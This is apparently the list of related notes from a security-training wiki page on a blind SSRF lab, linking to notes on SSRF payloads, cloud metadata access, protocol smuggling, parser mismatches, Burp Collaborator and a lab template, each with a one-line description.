- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the payload reference to work through against your own target.
- [[SSRF-to-Cloud-Metadata]] — what a real metadata hit looks like, and why a timeout is not one.
- [[Protocol-Smuggling-via-SSRF]] — turning a blind fetch into a protocol you can actually read data back from.
- [[Routing-Based-SSRF]] — the variant where the routing layer, not the application, makes the request.
- [[SSRF-via-Flawed-Request-Parsing]] — when the URL parser and the validator disagree.
- [[Burp-Collaborator]] — the commercial out-of-band service this lab reimplements locally, and what it adds.
- [[Practical-Labs/Lab-SSRF-and-Cloud-Metadata|Lab: SSRF and Cloud Metadata]] — the non-blind sibling, where you get to read the response.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
